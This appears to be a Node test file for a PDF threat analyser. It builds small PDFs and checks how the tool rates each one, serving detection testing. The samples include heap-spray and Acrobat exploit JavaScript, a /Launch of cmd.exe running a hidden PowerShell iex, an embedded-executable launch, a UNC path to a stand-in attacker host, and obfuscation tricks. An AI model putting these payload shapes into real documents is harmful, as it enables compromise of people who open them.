'use strict';
// ════════════════════════════════════════════════════════════════════════════
// pdf-risk.test.js — a PDF is rated for what it does, not for what ordinary
// PDFs carry (src/renderers/pdf-renderer.js, the PDF_* rules in
// src/rules/document-threats.yar).
//
// Each case is a small PDF built here and analysed twice: by the Node
// build (dist/loupe-mcp.js: pdf.js, the renderer, YARA and the verdict, as
// an analyst sees it) and by the renderer with no pdf.js, as when pdf.js
// cannot open a damaged file. The malicious shapes are inert: nothing here
// runs.
// They cover the places a looser check loses them: names written with #xx
// escapes, scripts in Flate streams, actions packed in object streams and
// split over a /Next chain.
// ════════════════════════════════════════════════════════════════════════════

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const zlib = require('node:zlib');

const REPO = path.resolve(__dirname, '..', '..');
const BUNDLE = path.join(REPO, 'dist', 'loupe-mcp.js');

// A PDF from numbered objects. A value is a dictionary string, or
// { dict, stream } for a stream object (`stream` bytes, `flate` to
// compress them). `packed` lists object numbers written into one Flate
// object stream each ([[n, n…], …]); a file with packed objects gets a
// cross-reference stream, as current writers save.
function buildPdf(objects, { packed = [], version = '1.7', trailer = '' } = {}) {
  const out = [Buffer.from(`%PDF-${version}\n%\xe2\xe3\xcf\xd3\n`, 'latin1')];
  let size = out[0].length;
  const push = (b) => { out.push(b); size += b.length; };
  const nums = Object.keys(objects).map(Number);
  const inStm = new Map();
  let next = Math.max(...nums) + 1;
  const stms = packed.map(list => {
    const n = next++;
    list.forEach((m, i) => inStm.set(m, { stm: n, i }));
    return { n, list };
  });
  const offsets = new Map();
  const streamObj = (n, dict, data) => {
    offsets.set(n, size);
    push(Buffer.from(`${n} 0 obj\n${dict.replace(/>>\s*$/, '')} /Length ${data.length} >>\nstream\n`, 'latin1'));
    push(data);
    push(Buffer.from('\nendstream\nendobj\n', 'latin1'));
  };
  for (const n of nums) {
    if (inStm.has(n)) continue;
    const v = objects[n];
    if (typeof v === 'string') {
      offsets.set(n, size);
      push(Buffer.from(`${n} 0 obj\n${v}\nendobj\n`, 'latin1'));
    } else {
      let data = Buffer.isBuffer(v.stream) ? v.stream : Buffer.from(v.stream, 'latin1');
      let dict = v.dict || '<< >>';
      if (v.flate) { data = zlib.deflateSync(data); dict = dict.replace(/>>\s*$/, '') + ' /Filter /FlateDecode >>'; }
      streamObj(n, dict, data);
    }
  }
  for (const { n, list } of stms) {
    let header = '', body = '';
    for (const m of list) { header += `${m} ${body.length} `; body += objects[m] + '\n'; }
    streamObj(n, `<< /Type /ObjStm /N ${list.length} /First ${header.length} /Filter /FlateDecode >>`,
      zlib.deflateSync(Buffer.from(header + body, 'latin1')));
  }
  const max = next;
  if (!stms.length) {
    const xref = size;
    let t = `xref\n0 ${max}\n0000000000 65535 f \n`;
    for (let n = 1; n < max; n++) {
      t += offsets.has(n) ? `${String(offsets.get(n)).padStart(10, '0')} 00000 n \n` : '0000000000 65535 f \n';
    }
    push(Buffer.from(`${t}trailer\n<< /Size ${max} /Root 1 0 R ${trailer}>>\nstartxref\n${xref}\n%%EOF\n`, 'latin1'));
    return Buffer.concat(out);
  }
  const xrefNum = next;
  const xrefAt = size;
  const rows = [];
  const row = (type, a, b) => { const r = Buffer.alloc(7); r[0] = type; r.writeUInt32BE(a, 1); r.writeUInt16BE(b, 5); rows.push(r); };
  row(0, 0, 0xFFFF);
  for (let n = 1; n < xrefNum; n++) {
    if (inStm.has(n)) row(2, inStm.get(n).stm, inStm.get(n).i);
    else if (offsets.has(n)) row(1, offsets.get(n), 0);
    else row(0, 0, 0);
  }
  row(1, xrefAt, 0);
  const data = zlib.deflateSync(Buffer.concat(rows));
  push(Buffer.from(`${xrefNum} 0 obj\n<< /Type /XRef /Size ${xrefNum + 1} /W [1 4 2] /Root 1 0 R ${trailer}/Filter /FlateDecode /Length ${data.length} >>\nstream\n`, 'latin1'));
  push(data);
  push(Buffer.from(`\nendstream\nendobj\nstartxref\n${xrefAt}\n%%EOF\n`, 'latin1'));
  return Buffer.concat(out);
}

const PAGES = {
  2: '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
  3: '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 120] >>',
};
const pdf = (objects, opts) => buildPdf(Object.assign({}, PAGES, objects), opts);
const catalog = (extra) => `<< /Type /Catalog /Pages 2 0 R ${extra || ''} >>`;
// A page with one link or form-field annotation (object 9) doing `action`.
const withAnnot = (sub, action) => ({
  3: '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 120] /Annots [9 0 R] >>',
  9: `<< /Type /Annot /Subtype /${sub} /Rect [0 0 100 20] ${sub === 'Widget' ? '/FT /Btn /T (b1) ' : ''}/A ${action} >>`,
});

let L, an, tmp, roots;
test.before(() => {
  assert.ok(fs.existsSync(BUNDLE), 'dist/loupe-mcp.js is missing: python3 scripts/build.py --node');
  L = require(BUNDLE);
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'loupe-pdf-'));
  roots = L.LoupeFiles.makeRoots([tmp]);
  an = L.LoupeAnalyser.create({ timeoutMs: 60000, memoryMb: 512 });
});
test.after(async () => {
  if (an) await an.close();
  if (tmp) fs.rmSync(tmp, { recursive: true, force: true });
});

let seq = 0;
async function analyse(bytes) {
  const file = path.join(tmp, `case-${++seq}.pdf`);
  fs.writeFileSync(file, bytes);
  const { entry } = await an.open(L.LoupeFiles.locate(roots, file), { roots });
  const root = entry.report.root;
  const drivers = ((root.verdict && root.verdict.drivers) || []).map(d => `${d.severity} ${d.label} ${d.detail || ''}`);
  const rows = (root.detections || []).map(d => `${d.severity} ${d.rule || ''} ${d.text || ''}`);
  return { tier: root.severity, drivers, rows, root };
}
// The renderer alone, without pdf.js: what is left when pdf.js cannot
// open a damaged file. It reads the object graph itself.
let Raw;
async function analyseRaw(bytes) {
  if (!Raw) {
    const { loadModules } = require('../helpers/load-bundle.js');
    Raw = loadModules(['src/constants.js', 'src/util/bytes.js', 'src/decompressor.js', 'src/container-yara.js',
      'src/inner-files.js', 'src/renderers/pdf-renderer.js'],
    { expose: ['PdfRenderer'], shims: { DecompressionStream, Blob, Response } });
  }
  const u8 = new Uint8Array(bytes);
  const f = await new Raw.PdfRenderer().analyzeForSecurity(u8.buffer, 'case.pdf');
  const drivers = f.externalRefs.filter(x => x.severity !== 'info').map(x => `${x.severity} ${x.url || x.value} ${x.note || ''}`);
  return { tier: f.risk, drivers, rows: [], raw: true };
}

// Each case runs twice: through the Node build (pdf.js, YARA and the
// verdict), and through the renderer without pdf.js.
function def(name, fn) {
  test(name, () => fn(analyse));
  test(`${name} — without pdf.js`, () => fn(analyseRaw));
}

const RANK = { low: 0, medium: 1, high: 2, critical: 3 };
function atLeast(r, tier, re) {
  assert.ok(RANK[r.tier] >= RANK[tier], `expected ≥ ${tier}, got ${r.tier}: ${r.drivers.join(' | ')}`);
  if (re) assert.ok(r.drivers.some(d => re.test(d)), `no driver matches ${re}: ${r.drivers.join(' | ')}`);
}
function exactly(r, tier) {
  assert.equal(r.tier, tier, `expected ${tier}: ${r.drivers.join(' | ')}`);
}

// ── What must still rate ────────────────────────────────────────────────────

def('auto-run JavaScript that evaluates decoded text is high', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /Type /Action /S /JavaScript /JS (var p = "%61%6c%65%72%74%28%31%29"; eval\\(unescape\\(p\\)\\);) >>',
  }));
  atLeast(r, 'high', /evaluates decoded text|eval/);
});

def('a heap spray with util.printf is critical, from a document-level script', async (analyse) => {
  const js = 'var sc = unescape("%u9090%u9090%u0c0c%u0c0c%u4141%u4141"); var b = sc;' +
    ' while (b.length < 0x40000) b += b; var a = []; for (var i = 0; i < 200; i++) a[i] = b + sc;' +
    ' util.printf("%45000f", 1.2e306);';
  const r = await analyse(pdf({
    1: catalog('/Names << /JavaScript 6 0 R >>'),
    6: '<< /Names [(x) 7 0 R] >>',
    7: '<< /S /JavaScript /JS 8 0 R >>',
    8: { stream: js, flate: true },
  }));
  atLeast(r, 'critical', /util\.printf/);
});

for (const [call, re] of [
  ['util.printf("%45000f", 1);', /util\.printf/],
  ['Collab.getIcon("N." + "x");', /Collab\.getIcon/],
  ['Collab.collectEmailInfo({ subj: "x", msg: "y" });', /collectEmailInfo/],
  ['media.newPlayer(null);', /media\.newPlayer/],
  ['this.getAnnots({ nPage: -1 });', /getAnnots/],
]) {
  def(`an Acrobat exploit call is high even on a click: ${call.split('(')[0]}`, async (analyse) => {
    const r = await analyse(pdf(Object.assign({ 1: catalog('/AcroForm << /Fields [9 0 R] >>') },
      withAnnot('Widget', `<< /S /JavaScript /JS (${call.replace(/[\\()]/g, '\\$&')}) >>`))));
    atLeast(r, 'high', re);
  });
}

def('/Launch of cmd.exe with parameters is critical', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /S /Launch /Win << /F (cmd.exe) /P (/c powershell -nop -w hidden -c iex) >> >>',
  }));
  atLeast(r, 'critical');
  if (!r.raw) assert.ok(r.rows.some(x => /critical PDF_Launch_Program/.test(x)), r.rows.join(' | '));
  assert.ok(r.drivers.some(d => /cmd\.exe/.test(d)), r.drivers.join(' | '));
});

def('/Launch of an executable behind a file specification is critical', async (analyse) => {
  const r = await analyse(pdf(Object.assign({ 1: catalog(), 10: '<< /Type /Filespec /F (invoice.exe) >>' },
    withAnnot('Link', '<< /S /Launch /F 10 0 R >>'))));
  atLeast(r, 'critical', /invoice\.exe/);
});

def('/OpenAction to a /URI is high', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction << /S /URI /URI (https://login.example.net/verify) >>'),
  }));
  atLeast(r, 'high', /^high https:\/\/login\.example\.net\/verify /);
});

def('/GoToR to a UNC path is high', async (analyse) => {
  const r = await analyse(pdf(Object.assign({ 1: catalog() },
    withAnnot('Link', '<< /S /GoToR /F (\\\\\\\\attacker.example\\\\share\\\\doc.pdf) /D [0 /Fit] >>'))));
  atLeast(r, 'high', /\\\\attacker\.example\\share\\doc\.pdf/);
});

def('exportDataObject launching an attached .exe is critical', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/Names << /EmbeddedFiles 10 0 R >> /OpenAction 5 0 R'),
    5: '<< /S /JavaScript /JS (this.exportDataObject\\({ cName: "update.exe", nLaunch: 2 }\\);) >>',
    10: '<< /Names [(update.exe) 11 0 R] >>',
    11: '<< /Type /Filespec /F (update.exe) /EF << /F 12 0 R >> >>',
    12: { dict: '<< /Type /EmbeddedFile >>', stream: 'MZ\x90\x00 inert test bytes' },
  }));
  atLeast(r, 'critical', /exportDataObject|update\.exe/);
});

def('#xx-escaped names and a Flate-compressed script are read', async (analyse) => {
  // /O#70enAction, /J#61vaScript, /J#53: an escaped name is the same name.
  const r = await analyse(pdf({
    1: '<< /Type /Catalog /Pages 2 0 R /O#70enAction 5 0 R >>',
    5: '<< /Type /Action /S /J#61vaScript /J#53 6 0 R >>',
    6: { stream: 'var x = unescape("%u4141%u4141%u4141%u4141"); eval(unescape(x));', flate: true },
  }));
  atLeast(r, 'high', /runs when the document opens/);
});

def('a script behind an ASCIIHex + Flate filter chain is read', async (analyse) => {
  const js = Buffer.from('Collab.getIcon("x");');
  const hex = zlib.deflateSync(js).toString('hex') + '>';
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /S /JavaScript /JS 6 0 R >>',
    6: { dict: '<< /Filter [/ASCIIHexDecode /FlateDecode] >>', stream: hex },
  }));
  atLeast(r, 'high', /Collab\.getIcon/);
});

def('a script split over a /Next chain in two object streams is read as a whole', async (analyse) => {
  // The catalog and the first action in one object stream, the next in
  // another; the spray and the exploit call are in different scripts.
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /S /JavaScript /JS (var s = unescape\\("%u0c0c%u0c0c%u0c0c%u0c0c"\\);) /Next 6 0 R >>',
    6: '<< /S /JavaScript /JS 7 0 R >>',
    7: { stream: 'media.newPlayer(null);', flate: true },
  }, { packed: [[1, 5], [6]], version: '1.5' }));
  atLeast(r, 'critical', /media\.newPlayer/);
});

def('auto-run script that cannot be read is medium and says so', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /S /JavaScript /JS 6 0 R >>',
    // Flate-labelled bytes that do not inflate: neither pdf.js nor Loupe
    // can read the script.
    6: { dict: '<< /Filter /FlateDecode >>', stream: '\x78\x9c\xff\xfe\x00\x13\x37\xde\xad\xbe\xef' },
  }));
  exactly(r, 'medium');
  assert.ok(r.drivers.some(d => /could not be read/.test(d)), r.drivers.join(' | '));
});

def('auto-run script that opens a URL is high', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R'),
    5: '<< /S /JavaScript /JS (app.alert\\("Loading document..."\\); app.launchURL\\("https://cdn.example.org/doc.php", true\\);) >>',
  }));
  atLeast(r, 'high', /launchURL/);
});

// ── What ordinary PDFs carry ────────────────────────────────────────────────

def('form scripts, a view open action and links are low', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction [3 0 R /Fit] /AcroForm << /Fields [9 0 R] >>'),
    3: '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 120] /Annots [9 0 R 10 0 R] >>',
    9: '<< /Type /Annot /Subtype /Widget /FT /Tx /T (amount) /Rect [0 0 100 20] /AA << /F << /S /JavaScript /JS (AFNumber_Format\\(2, 0, 0, 0, "", true\\);) >> /K << /S /JavaScript /JS (AFNumber_Keystroke\\(2, 0, 0, 0, "", true\\);) >> >> >>',
    10: '<< /Type /Annot /Subtype /Link /Rect [0 30 100 50] /A << /S /URI /URI (https://www.example.org/help) >> >>',
  }));
  exactly(r, 'low');
});

def("Adobe's Reader version check is low", async (analyse) => {
  const vars = 'if (typeof(ADBE.Reader_Value_Asked) == "undefined") ADBE.Reader_Value_Asked = false; ' +
    'ADBE.Reader_Value_New_Version_URL = "http://cgi.adobe.com/special/acrobat/update"; ' +
    'ADBE.Viewer_Value_New_Version_URL = "http://cgi.adobe.com/special/acrobat/update";';
  const check = 'if (app.viewerVersion < 9.0) { if (app.alert(ADBE.Reader_string_Need_New_Version_Msg, 1, 1) == 1) ' +
    'this.getURL(ADBE.Reader_Value_New_Version_URL + ADBE.SYSINFO, false); } ' +
    'else app.launchURL(ADBE.Viewer_Value_New_Version_URL + ADBE.SYSINFO, true);';
  const r = await analyse(pdf({
    1: catalog('/Names << /JavaScript 6 0 R >>'),
    6: '<< /Names [(!ADBE::0100_VersChkVars) 7 0 R (!ADBE::0200_VersChkCode) 8 0 R] >>',
    7: '<< /S /JavaScript /JS 11 0 R >>',
    8: '<< /S /JavaScript /JS 12 0 R >>',
    11: { stream: vars, flate: true },
    12: { stream: check, flate: true },
  }));
  exactly(r, 'low');
});

def('the same check pointing somewhere else is rated', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/Names << /JavaScript 6 0 R >>'),
    6: '<< /Names [(!ADBE::0200_VersChkCode) 7 0 R] >>',
    7: '<< /S /JavaScript /JS (ADBE.Reader_Value_New_Version_URL = "https://reader-update.example.net/get"; this.getURL\\(ADBE.Reader_Value_New_Version_URL, false\\);) >>',
  }));
  atLeast(r, 'high', /getURL/);
});

def('print on open, a sibling GoToR, a GoToE into an attachment and JBIG2 are low', async (analyse) => {
  const r = await analyse(pdf({
    1: catalog('/OpenAction 5 0 R /Names << /EmbeddedFiles 12 0 R >>'),
    3: '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 300 120] /Annots [9 0 R 10 0 R] /Resources << /XObject << /Im 11 0 R >> >> >>',
    5: '<< /S /JavaScript /JS (this.print\\({bUI: true, bSilent: false}\\);) >>',
    9: '<< /Type /Annot /Subtype /Link /Rect [0 0 100 20] /A << /S /GoToR /F (chapter2.pdf) /D [0 /Fit] >> >>',
    10: '<< /Type /Annot /Subtype /Link /Rect [0 30 100 50] /A << /S /GoToE /T << /R /C /N (annex.pdf) >> /D [0 /Fit] >> >>',
    11: { dict: '<< /Type /XObject /Subtype /Image /Width 8 /Height 8 /BitsPerComponent 1 /Filter /JBIG2Decode >>', stream: '\x00\x00' },
    12: '<< /Names [(annex.pdf) 13 0 R] >>',
    13: '<< /Type /Filespec /F (annex.pdf) /EF << /F 14 0 R >> >>',
    14: { dict: '<< /Type /EmbeddedFile /Subtype /application#2Fpdf >>', stream: '%PDF-1.4\n%%EOF\n' },
  }));
  exactly(r, 'low');
});

def('/Launch of a document is medium, not critical', async (analyse) => {
  const r = await analyse(pdf(Object.assign({ 1: catalog() },
    withAnnot('Link', '<< /S /Launch /F (appendix.pdf) >>'))));
  exactly(r, 'medium');
});
